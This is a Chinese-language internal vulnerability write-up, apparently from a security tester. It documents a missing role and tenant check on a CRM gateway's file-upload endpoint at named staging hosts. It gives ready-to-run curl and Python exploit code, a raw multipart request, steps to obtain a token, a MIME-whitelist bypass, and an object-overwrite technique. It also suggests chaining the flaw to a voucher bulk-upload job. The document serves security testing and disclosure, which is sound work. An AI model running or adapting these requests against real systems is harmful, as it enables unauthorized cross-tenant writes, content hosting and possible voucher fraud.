## 一句话

`PUT /v1/file-upload/upload`（CRM 网关 `{stage|prod}-platform-<brand>-crm.<domain>`）只校验两件事：**任意有效登录** + **请求头 storeId 是一个真实存在的 store**。既不做角色校验，也不做「调用者 → 该 store」的租户归属校验。

后果：任意租户的普通管理员（乃至 AUDIT 这种只读审计角色、dpId 为 `"*"` 的主体）都能把文件写进**别人 store** 的 public/private S3 桶，`objectName` 完全自选。同一组请求打到上游服务 `{stage|prod}-platform-exlr8.exlr8now.com` 全部 403 `Action not allowed` ⇒ **缺口唯一落在 CRM 网关层**，不是 token 问题、不是上游服务问题。

## 前置条件（三条缺一不可）

1. **一枚任意有效 B2B Bearer**。任意角色均可，包括他人租户的 `DP_ADMIN_WITH_SUB_DP`、`SUB_DP_ADMIN`，以及 `dpId="*"` 的 `AUDIT` 主体。
   取法：`POST https://{stage|prod}-platform-exlr8.exlr8now.com/v1/users/b2b/login`，body `{"email":"<账号>","password":"<口令>"}` → 200 返回 HS256 JWT（payload 含 cpId / dpId / role / userID，TTL 3600s）。
   stage CRM 与上游共用同一 JWT 签名密钥（见 kb#27196），故上游签发的 token 在 CRM 网关同样被接受。
2. **一个真实存在的 storeId slug**（例：`kstore-global`、`<other-store-slug>`）。该请求头**只做存在性校验**，不要求与 token 的 dpId 归属匹配——这是本条的核心。
3. **直连，不绕代理**：`curl --noproxy '*'`，或 python `http.client` / `requests(trust_env=False)`。本机 mitmproxy 会改写 multipart 与响应体，是本类目标**头号假阴性来源**。

## 请求

三字段 multipart：`objectName`（完全自选）、`accessibilityOfUpload`（`public` | `private`）、`file`（filename + part Content-Type）。

```http
PUT /v1/file-upload/upload HTTP/1.1
Host: stage-platform-kstore-crm.kstore.global
Authorization: Bearer <JWT of a NON-owner tenant subject>
storeId: <store-slug>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary<rand>

------WebKitFormBoundary<rand>
Content-Disposition: form-data; name="objectName"

zz-qa-<ts>-crm-public.csv
------WebKitFormBoundary<rand>
Content-Disposition: form-data; name="accessibilityOfUpload"

public
------WebKitFormBoundary<rand>
Content-Disposition: form-data; name="file"; filename="zz-qa.csv"
Content-Type: text/csv

voucherPin,denomination,currency,expiryDate
ZZ-QA-<ts>-01,10,INR,2027-12-31
------WebKitFormBoundary<rand>--
```

```bash
H=https://stage-platform-kstore-crm.kstore.global
TOK='<任意租户 Bearer>'; SID='<真实 store-slug>'; TS=$(date +%s)
printf 'voucherPin,denomination,currency,expiryDate\nZZ-QA-%s,10,INR,2027-12-31\n' "$TS" > zz-qa.csv
curl -sS --noproxy '*' -X PUT "$H/v1/file-upload/upload" \
  -H "Authorization: Bearer $TOK" -H "storeId: $SID" \
  -F "objectName=zz-qa-$TS.csv" -F "accessibilityOfUpload=public" \
  -F "file=@zz-qa.csv;filename=zz-qa.csv;type=text/csv" \
  -w '\nHTTP=%{http_code}\n'
```

回显：

```json
{"fileUrl":"https://platform-exlr8-public-bucket.s3.ap-south-1.amazonaws.com/zz-qa-<ts>.csv"}
```

private 档把 `accessibilityOfUpload` 改成 `private`，回吐 `platform-exlr8-private-bucket` 的 URL，其余不变。

python 复现（更稳，彻底避开代理与 curl 的 multipart 差异）：

```python
import http.client, ssl, json, uuid
ctx = ssl._create_unverified_context()
b = "----" + uuid.uuid4().hex
parts = []
for name, val in [("objectName", f"zz-qa-{TS}.csv"), ("accessibilityOfUpload", "public")]:
    parts.append(f"--{b}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{val}\r\n".encode())
parts.append((f"--{b}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"zz-qa.csv\"\r\n"
              f"Content-Type: text/csv\r\n\r\n").encode() + open("zz-qa.csv","rb").read() + b"\r\n")
parts.append(f"--{b}--\r\n".encode())
body = b"".join(parts)
c = http.client.HTTPSConnection("stage-platform-kstore-crm.kstore.global", 443, context=ctx, timeout=30)
c.request("PUT", "/v1/file-upload/upload", body=body, headers={
    "Authorization": "Bearer " + TOK, "storeId": SID,
    "Content-Type": f"multipart/form-data; boundary={b}", "Content-Length": str(len(body))})
print(c.getresponse().status, c.getresponse().read()[:400])
```

## 判据（四条同时成立才算命中）

1. **CRM 侧**：非归属租户 Bearer + 真实 storeId → `200`，回 `fileUrl` 指向 `platform-exlr8-public-bucket`（public 档）或 `platform-exlr8-private-bucket`（private 档）。
2. **public 桶回读**：对 `fileUrl` 做**匿名** GET → `200`，`Content-Type` 与上传声明一致，body 的 **sha256 与上传字节逐字节相等**（证明确实落盘且内容完整，不是只回了个假 URL）。
3. **private 桶**：匿名 GET → `403 AccessDenied`（桶私有），但 CRM 仍回 `fileUrl` ⇒ 写入动作成功。
4. **决定性对照**：同一 Bearer、同一 multipart，仅把 Host 换成上游 `{stage|prod}-platform-exlr8.exlr8now.com` 的同路径 → `403 {"error":"Action not allowed","errCode":"FORBIDDEN"}`。
   CRM 200 vs 上游 403，唯一变量就是网关层 ⇒ 证明缺的是 **CRM 网关的角色+租户校验**。
5. **负对照**：去掉 `storeId` 头 → `401 {"error":"unauthenticated","errCode":"UNAUTHORIZED"}`。说明 storeId 只是「必填」，填什么都不校验归属。

补充：把 `objectName` 写成 `b2bReports/SALES_REPORT/...` → 200，且匿名回读 sha256 一致；说明可往业务领域前缀投放对象。

## 鉴权三档矩阵（补充实测，finding 1756）

每发重签，逐档对照：

| 主体 | public 档 | private 档 | 说明 |
|---|---|---|---|
| 无 Authorization | `401|103B` `{"error":"unauthenticated","errCode":"UNAUTHORIZED"}` | 同左 | 鉴权前置存在 |
| `Bearer aaa.bbb.ccc`（垃圾） | `401|103B` 同形 | 同左 | 非「有头就放」 |
| 最低权 `INTEGRATED_DP_OPERATOR`（dpId=d696eb17） | `200` + fileUrl | `200` + fileUrl | **角色不校验** |
| `PHYSICAL_CP_ADMIN`（dpId 为空） | `200` | `200` | 空 dpId 也不影响 |
| storeId=`zz-nosuch-store` | `401|103B` | 同左 | 只校验 store 是否存在 |

**跨 store**：同一低权 token 依次用 `storeId: kstore-global / ht-kstore-india（dpID d2ed405d）/ times-now-kstore-india（dpID 89c9fc...）` → 三个真实 store 全部 `200` 上传成功。⇒ 仅校验 storeId 是否真实存在，不校验调用者与该 store 的关系。

## objectName 完全自选 + 覆盖写

- 任意子目录前缀、**其它 store 的前缀**、多层深路径、含 `../` 的值 → 全部 `200`。
- `../` 只作为 S3 key 的字面字符串存储，**未证明能逃逸桶前缀**，也未尝试覆盖他人既有对象（避免破坏）。
- **无唯一性保护**：同一 key 连续两次 PUT（第一版 `version,A`、第二版 `version,B`）→ 两次均 `200`，匿名回读为 `version,B` ⇒ 对象被覆盖。本项仅覆盖自造对象。
- 可写入的领域前缀：`b2bReports/SALES_REPORT/`、`bulkUploads/VOUCHER_BULK_UPLOAD/` 等。
  与 kb#27371（`/v1/jobs/enqueue` 的 `VOUCHER_BULK_UPLOAD` 消费端，worker 按 `fileUrl` 自行 GetObject）天然衔接：本端点 = 上游「投放任意对象」的写面，27371 = 下游消费面。
  与 kb#27101（`b2bReports/DP_ORDER_REPORT/` 匿名读）构成同一 public 桶的读/写两侧。
  **本条目未闭环**：把对象投到 `bulkUploads/VOUCHER_BULK_UPLOAD/` 后作业停在 `PROCESSING_FILE`，未产出券。

## 内容类型白名单（按**声明的 part Content-Type** 判定，不看扩展名）

| part Content-Type | 结果 |
|---|---|
| `text/csv`、`image/png`、`image/jpeg`、`image/gif`、`image/webp` | `200` |
| `text/plain`、`application/json`、`application/pdf`、`text/javascript`、`application/zip`、`image/svg+xml`、`text/html`、xlsx/xls/docx MIME | `400 {"error":"unsupported file type: <ct>"}` |
| 空 Content-Type / `application/xml` | `400` |

绕过形态（仅改变 MIME，不改变可执行性）：
- `.csv` 文件声明 `image/png` → 200；`.png` 声明 `text/csv` → 200；`.html` 声明 `image/png` → 200，且匿名回读 `Content-Type: image/png`（响应头跟随声明值，不做内容嗅探）。

⇒ 本条定位是**跨租户任意内容托管 / 对象投放**，不是同源 HTML 渲染。可把任意文本/二进制以图片 MIME 托管在官方 S3 域名下，但**不具备 HTML 执行面**；若目标是「主域同源渲染」，需另测 S3 `response-content-type` 覆盖类打法（参考 kb#728），不要拿本条直接外推。

## 上游同构（⚠ 两条记录的结论不一致，复测前不要二选一）

- 本条（finding 1761 的矩阵）：同一 Bearer 打上游 `stage-platform-exlr8.exlr8now.com` 同路径 → **403 `Action not allowed`**。
- finding 1756 记录：上游同路径 `ZERO→401|111B`、`LOW→200`、`PHYSICAL_CP_ADMIN→200`、**带/不带 storeId 头均 200**，且能把自造对象写进 `b2bReports/SALES_REPORT/...` 并匿名回读 65B text/csv 字节一致。

差异可能来自主体/角色、storeId 头、或上游实例版本不同。**使用前先跑一次三档矩阵确认该实例到底是 403 还是 200**；不要把两个结论混合写进报告。

## 常见失败原因（按踩坑概率排序）

1. **走了代理** → 200 变 403/502/000，或 multipart 被改写、body 截断。必须 `--noproxy '*'` / `trust_env=False`。这是最大假阴性来源。
2. **storeId 缺失** → 401 `unauthenticated`；**storeId 不是真实 slug** → 401/404。二者都不是"没有漏洞"。
3. **Content-Type 用了 text/html / application/xml / 空值** → 400 白名单拒绝，别误判为上传失败。
4. **桶名混淆**：本端点写的是 `platform-exlr8-public-bucket` / `platform-exlr8-private-bucket`（ap-south-1）；历史上另一套 `stage-platform-exlr8-public` 桶里的旧 key 在新桶取不到（403/404），别拿旧 key 否定本条。
5. **prod 未验证**：本条在 stage 实锤，prod 同构需重新跑同一矩阵，不要直接外推。
6. **只测「自己的 store」**：若 token 的 dpId 恰好等于该 store 的 `configs.dpID`，那是「写自己的 store」，不构成跨租户证据（见下方勘误）。
7. **匿名回读的期望值搞错**：public 档应 200 且 sha256 相等；private 档应 403 AccessDenied（写入成功但不可匿名读）。

## 与既有条目的关系（合并口径）

- **勘误 finding 1756（跨租户部分）**：其举证账号的 `dpId` 恰等于 stage `kstore-global` 的 `configs.dpID`，故对 `kstore-global` 的写入属「写自己的 store」，**不能单独作为跨租户证据**。本条用三个明确非归属租户主体重做，并加上游对照，故跨租户结论以本条为准。
  但 1756 的其余事实仍然独立有效并已并入本文：鉴权三档矩阵、`INTEGRATED_DP_OPERATOR` 最低权可写、`PHYSICAL_CP_ADMIN`（dpId 为空）可写、public 桶匿名逐字节回读、private 档匿名 403、objectName 覆盖写、完整 MIME 白名单、`b2bReports/SALES_REPORT/` 前缀投放。
- **kb#27371**：`/v1/jobs/enqueue` 的 `VOUCHER_BULK_UPLOAD` 消费端（消费 fileUrl），本条是其上游写面。
- **kb#27101**：public 桶 `b2bReports/DP_ORDER_REPORT/` 的匿名读面，本条证明同一桶可被跨租户写。
- **kb#1271**（负面）：`PUT /v1/stores/{storeId}/products|landing-pages` 被全局 Bearer 中间件挡死；**不适用于本端点**——本端点过了 Bearer 之后没有第二层角色/租户校验，这是两条独立的门。
- **kb#1175**：另一套桶（pre-prod-admin-bucket 自定义域）的匿名 PUT，成因是桶 ACL 直接放开；本条是应用层上传 API 的鉴权缺失，不同主机不同机理。

## 诚实边界

- `../` 仅在 S3 key 中作为字面字符串，未证明可逃逸桶前缀。
- 未尝试覆盖他人已存在对象（仅覆盖自造对象）。
- `VOUCHER_BULK_UPLOAD` 下游链路未闭环（job 恒 `PROCESSING_FILE`、metrics 全 0，未见 COMPLETED / successfulRows>0 / 券入库）。
- 无法用 `text/html` 回源（受 MIME 白名单挡），故不主张 output encoding / stored XSS。
- 未验证 prod 同构；未验证除 text/html 以外的 polyglot/白名单绕过。
- 上游端点行为存在两套互相冲突的记录（见上文），需复测。

## 复现产物

`/root/artex/data/tasks/189/i73021/{final_matrix.py, cross_tenant.py, objectname_probe.py, html_probe.py, upstream_report_probe.py, matrix.py, matrix2.py, up_focus.py, cross_store.py, upload_types_probe.py, types2.py, types3.py, verify_bytes.py, overwrite_path.py, chain_check.py, poll_chain.py}` 及同名 `.json` 输出；原始回执 `/root/artex/data/tasks/189/i73081/`（finding 1756 那批）。环境：2026-11-11 00:44–01:03 UTC，python `http.client`，SSL 不校验，`trust_env=False`（绕开本机 mitmproxy）。